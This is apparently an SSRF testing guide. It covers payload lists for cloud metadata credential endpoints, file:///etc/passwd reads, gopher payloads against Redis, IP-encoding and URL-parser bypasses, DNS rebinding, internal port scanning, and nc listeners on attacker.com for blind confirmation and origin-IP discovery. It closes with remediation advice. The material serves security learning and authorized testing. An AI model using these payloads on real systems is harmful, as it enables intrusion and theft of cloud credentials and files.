# 🌐 Server-Side Request Forgery (SSRF)

SSRF occurs when an attacker can make the **server itself send HTTP(S) or other protocol requests** to a destination of the attacker's choosing, instead of the destination the application intended.

This lets an attacker reach **internal-only services, cloud metadata endpoints, and other systems** that are not directly reachable from the internet, often leading to internal network compromise, credential theft, or RCE via chained vulnerabilities.

## 🧠 1. What is SSRF?

Many web applications fetch remote resources on behalf of the user via functions like:

- `requests.get()` / `urllib` (Python)
- `file_get_contents()` / `curl_exec()` (PHP)
- `URL.openConnection()` / `HttpClient` (Java)
- `axios.get()` / `http.request()` (Node.js)

If the URL, host, or IP used in these calls is attacker-controlled (fully or partially) and not properly validated, an attacker can redirect the request to internal resources, cloud metadata services, or other backend systems.

## 📥 2. Vulnerable Code Example & Mechanics

### Python Example

```
import requests

def fetch_preview(url):
    # No validation on destination host
    return requests.get(url).text
```

If the input provided is: `http://169.254.169.254/latest/meta-data/`

The server itself issues a request to the cloud metadata endpoint and returns the result to the attacker, who would otherwise have no direct network path to it.

## ⚡ 3. SSRF Variants

- **Basic / In-band SSRF:** The response body of the forged request is returned directly to the attacker.
- **Blind SSRF:** The request is made server-side, but no response content is returned — detected via timing, side effects, or OOB interaction.
- **Semi-Blind SSRF:** Partial information leaks (e.g., different error messages or status codes for open vs closed ports).
- **SSRF via Redirect:** An allow-listed URL responds with a 3xx redirect to an internal/forbidden address, bypassing a naive allowlist check that only validates the first URL.

## 📍 4. Attack Surface & Discovery

### Common Parameter Names

- **Fetch / Preview:** `url`, `link`, `src`, `path`, `dest`, `redirect`, `return`, `next`, `continue`
- **Media / Import:** `image`, `avatar`, `logo`, `thumbnail`, `feed`, `callback`, `webhook`
- **Integration:** `api_url`, `endpoint`, `host`, `domain`, `server`, `proxy`
- **File / Document:** `file`, `document`, `import`, `template`

### Vulnerable Application Features

- **Link Previews / Unfurling:** Chat apps, social platforms, Slack/Discord-style embed generators.
- **Webhooks:** User-configured callback URLs (payment gateways, CI/CD, notification systems).
- **PDF / Document Generators:** `wkhtmltopdf`, headless Chrome renderers fetching external resources (CSS, images, iframes).
- **Image Processing:** Avatar uploaders that fetch from a URL, OCR/ image-from-URL features.
- **Import / Integration Tools:** "Import from URL", RSS/Atom feed readers, XML parsers fetching external DTDs (XXE-to-SSRF).
- **Cloud-Hosted Apps:** Anything running on AWS/GCP/Azure/Alibaba where the metadata service is reachable from the instance.

### Discovery Techniques

- **Parameter Fuzzing:** `ffuf` / `arjun` to surface hidden URL-accepting parameters.
- **Feature Hunting:** Any "fetch from URL", "import", "webhook test", or "preview" button.
- **Client-Side Code Analysis:** Reviewing JS for endpoints that take attacker-supplied URLs server-side.
- **Response Timing Baseline:** Compare response time for a known-reachable vs known-unreachable host to build a blind-SSRF oracle.

## 🧩 5. Context Fingerprinting

Before crafting payloads, determine how the input is used server-side:

1. **Full URL vs. Host/Path Fragment:** Can you control the scheme, host, port, and path, or only part of it (e.g., only a path appended to a fixed host)?
2. **Validation Logic:** Is there an allowlist, blocklist, or regex on the host? Does it resolve DNS before or after the check (TOCTOU)?
3. **Protocol Support:** Does the fetching library support more than `http(s)://`? (e.g., `file://`, `gopher://`, `dict://`, `ftp://`)
4. **Network Position:** Is the app on-prem (target internal RFC1918 ranges) or cloud-hosted (target the cloud metadata IP)?
5. **Execution Mode:**
   - **In-band:** Response of the forged request (or part of it) is shown to the attacker.
   - **Blind:** No content returned; detect via timing or external interaction.
   - **Out-of-Band (OOB):** Only confirmable via an external listener receiving the forged request.

## 🧪 6. Testing Methodologies

### 6.1 Non-Blind Testing (Direct Response Reflection)

Supplying internal or cloud targets and checking if their content is reflected:

```
http://127.0.0.1/
http://localhost/
http://0.0.0.0/
http://[::1]/
http://169.254.169.254/latest/meta-data/        --> AWS metadata
http://169.254.169.254/latest/meta-data/iam/security-credentials/
http://metadata.google.internal/computeMetadata/v1/   --> GCP metadata (needs Metadata-Flavor: Google header)
http://169.254.169.254/metadata/instance?api-version=2021-02-01  --> Azure metadata (needs Metadata header)
```

### 6.2 Allowlist / Blocklist Bypass Payloads

```
# Alternate IP encodings for 127.0.0.1
http://0177.0.0.1/            --> octal
http://2130706433/            --> decimal
http://0x7f.0x0.0x0.0x1/      --> hex
http://127.1/                 --> short form

# DNS tricks
http://localtest.me/          --> resolves to 127.0.0.1
http://attacker.com.127.0.0.1.nip.io/
http://spoofed.burpcollaborator.net/   --> attacker-controlled DNS, resolves to internal IP via rebinding

# Userinfo / parsing confusion
http://expected-allowed-host@attacker.com/
http://attacker.com#expected-allowed-host
http://attacker.com\@expected-allowed-host/

# Redirect-based bypass (open redirect you control chains into SSRF)
http://attacker.com/redirect?to=http://169.254.169.254/
```

### 6.3 Blind — Time-Based Detection

Comparing response time for reachable vs filtered/non-routable internal targets:

```
http://10.0.0.1:22/     --> likely fast refuse/connect if closed, slow if filtered
http://192.168.0.1:3389/
http://internal-service.local:8080/
```

### 6.4 Blind / OOB — External Interaction

Using an external collaborator domain to confirm the server actually issues the request when no output or timing signal is available:

```
http://<unique-id>.interactsh.com/
http://<unique-id>.burpcollaborator.net/
http://webhook.site/<unique-id>
```

Also useful for DNS-rebinding style confirmation and for testing whether the server resolves DNS at all before any filtering happens.

### 6.5 Port Scanning via SSRF

Abusing the forging server as a network scanner by measuring response time/behavior per port, since it has network reach the attacker doesn't:

```
url=http://target-internal-ip:22
url=target-internal-ip:22
url=http://target-internal-ip:3306
url=http://target-internal-ip:6379
```

Closed vs filtered vs open ports usually differ in response time or error type (connection refused vs timeout vs valid response), which lets you fingerprint the internal network's open services one port at a time.

### 6.6 Protocol Smuggling (Non-HTTP Schemes)

When the fetching library supports arbitrary schemes, this can escalate SSRF to local file read or protocol-level interaction with internal services:

```
file:///etc/passwd
file:///c:/windows/win.ini
gopher://127.0.0.1:6379/_%0d%0aSET%20key%20value%0d%0a   --> Redis via Gopher
dict://127.0.0.1:11211/stats                              --> Memcached
ftp://127.0.0.1/
```

#### file:// — Local File Read / Directory Listing

```
file://
file:///etc/passwd
http://target.com/index.php?file:///etc/passwd    --> parameter accepts a wrapped scheme instead of a plain path
```

#### dict:// — Raw TCP Interaction

`dict://` is useful to confirm arbitrary TCP connect-back capability and to probe/interact with plaintext TCP services:

```
dict://
dict://127.0.0.1:6379                 --> probe Redis
dict://target-internal-ip:2121/hello  --> arbitrary banner-grab / interaction

# On attacker-controlled host, set up a listener first:
nc -l 2121
# then trigger:
dict://attacker.com:2121/hello
```

### 6.7 Confirming Blind SSRF with a Listener

The simplest first check for blind SSRF — confirm the server actually makes outbound requests at all before investing in bypasses:

```
1. On an attacker-controlled host: nc -l 2121
2. Trigger the vulnerable parameter: url=http://attacker.com:2121
3. A connection on the listener confirms the server-side request is real
```

## 🎯 7. Origin IP Disclosure Behind a CDN/WAF

If the target site sits behind a CDN or WAF (e.g., Cloudflare), SSRF can be used to make the **server itself** reach out and reveal its real **origin IP**, bypassing the CDN entirely:

- Any SSRF that lets you fetch a URL you fully control (an attacker-owned domain/listener) causes the **origin server** — not the CDN edge node — to make the outbound connection.
- Logging the source IP of that inbound connection on your own listener reveals the real origin IP, since the request never passes back through the CDN.

```
1. On attacker-controlled host: nc -lvnp 2121   (or run a simple HTTP listener)
2. Trigger the vulnerable parameter: url=http://attacker.com:2121/
3. Check the listener logs — the source IP of the connection is the application's real origin IP, not a CDN edge IP
```

This is especially effective with **webhooks, "import from URL", PDF generators, and avatar/image-from-URL features**, since those typically run on the actual application server rather than at the CDN edge.

Once the origin IP is known, the CDN/WAF can potentially be bypassed entirely for further testing (e.g., connecting directly to the origin IP with the `Host` header set to the target domain), so this issue is often chained with other findings rather than reported in isolation.

## 🛡️ 8. Filter Evasion & Encoding Bypass

When the host/IP is validated by a naive blocklist or regex:

- **IP Format Variation:** octal, hex, decimal, and shortened IPv4 forms (see 6.2) often aren't normalized before the check.
- **IPv6 Variants:** `http://[::ffff:127.0.0.1]/`, `http://[0:0:0:0:0:ffff:127.0.0.1]/`.
- **DNS Rebinding:** Domain resolves to an allowed IP at validation time, then to an internal IP at request time (TOCTOU between check and fetch).
- **Open Redirect Chaining:** Point at an allowlisted domain that 3xx-redirects to the real internal target, bypassing checks that only validate the first-hop host.
- **URL Parser Confusion:** Exploit differences between how the validation code and the actual HTTP client parse the URL (userinfo `@`, backslashes, fragment `#`, double slashes) so each sees a different host.
- **Case/Whitespace Tricks:** `Http://`, trailing dots (`http://169.254.169.254./`), or embedded whitespace/control characters against loosely written regex.

### 8.1 Extended Bypass Payload Bank (Loopback / Internal Address Obfuscation)

```
http://[::]:5001
http://0:5001
http://[::1]:5001
http://ip6-loopback:5001

http://0x7f000001:5001         --> hex form of 127.0.0.1
http://2130706433:5001         --> decimal form of 127.0.0.1
http://0177.0.0.1:5001         --> octal form of 127.0.0.1

http://[0000::1]:5001
http://[0:0:0:0:0:ffff:127.0.0.1]:5001
http://[::ffff:127.0.0.1]:5001

http://localtest.me:5001       --> public DNS record resolving to 127.0.0.1
http://localh.st:5001          --> same idea
http://sub.target.com.127.0.0.1.nip.io:5001   --> wildcard DNS service embedding the target IP in the hostname
```

### 8.2 Authority / Userinfo Parser Confusion

Different URL parsers (validation code vs. the actual HTTP client) can disagree on what the "host" is when a URL contains userinfo (`user:pass@`) or multiple `@`/`#` characters:

```
http://app1.target.com                      --> baseline allowed host
http://admin:1234@app1.target.com           --> userinfo before an allowed host, still resolves to app1.target.com
http://app1.target.com@localhost:5555       --> validator sees "app1.target.com" as userinfo and may allow it; browser/HTTP client connects to localhost
http://app1.target.com@attacker.com         --> same trick redirecting the real connection to attacker.com
```

### 8.3 DNS Rebinding Lab Setup (for authorized local testing)

A minimal way to build your own DNS-rebinding test environment using `bind9`, to validate whether an app re-resolves and re-checks the host at request time (not just at validation time):

```
nano /etc/bind/zones/target.com.txt

testapp     172800    IN    A    127.0.0.1
testapp1    172800    IN    A    192.168.1.100
testapp2    172800    IN    A    10.10.10.45

named-checkzone target.com /etc/bind/zones/target.com.txt
systemctl restart bind9
```

Point a subdomain you control at this zone, then alternate the DNS record's TTL/answer between an allowed external IP and an internal IP between the validation request and the actual fetch, to catch TOCTOU (time-of-check-to-time-of-use) gaps in host validation.

## ✅ 9. Confirmation & Classification Matrix

| Result Type | Description | Verification Criterion |
|---|---|---|
| **Direct (In-band)** | Forged request's response body or headers returned to attacker | Internal content reflected (e.g., metadata JSON, internal page HTML) |
| **Semi-Blind** | Differentiated behavior without full response | Distinct status codes / error messages / response length for open vs closed targets |
| **Indirect (Blind)** | No content, but behavior changes | Measurable timing delay or app state change correlating with reachability |
| **Out-of-Band (OOB)** | Interaction logged on external listener | HTTP request or DNS query received on collaborator/listener |

_Note: Always capture a baseline request (to a known-good external URL and a known-bad/unreachable one) to calibrate timing and response differences before testing._

## ⚒️ 10. Analysis Tools & Payload Repositories

- **Burp Suite:** Manual testing, Collaborator for OOB/blind detection, match-and-replace for automated host rewriting.
- **SSRFmap:** Automated SSRF exploitation tool chaining common gadgets (Redis, FastCGI, etc.).
- **Gopherus:** Generates Gopher-protocol payloads for exploiting internal services (Redis, MySQL, SMTP, etc.).
- **interactsh / webhook.site:** OOB interaction listeners for blind SSRF confirmation.
- **Payload Resources:** [PayloadsAllTheThings - SSRF](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Server%20Side%20Request%20Forgery)

## 🛡️ 11. Prevention & Remediation

- ❌ **Avoid Raw User-Supplied URLs:** Never pass a fully attacker-controlled URL directly into a server-side fetch call.
- ✅ **Strict Allowlisting:** Validate destination host against an allowlist of known-good domains/IPs, resolved and re-checked at request time (not just at validation time).
- ✅ **Disable Unneeded Protocols:** Restrict the fetching client to `http(s)` only; block `file://`, `gopher://`, `dict://`, `ftp://`, etc.
- ✅ **Block Internal Ranges:** Deny requests to loopback, link-local (incl. `169.254.169.254`), and RFC1918 private ranges at the network layer, not just in application code.
- ✅ **Disable Redirect Following:** Or re-validate the destination host after every redirect hop.
- ✅ **Network Segmentation:** Run the fetching service with no route to sensitive internal services or cloud metadata endpoints (e.g., enforce IMDSv2 on AWS, use metadata firewalling).
- ✅ **Principle of Least Privilege:** Minimize what the fetching service's credentials/role can access if SSRF is exploited.
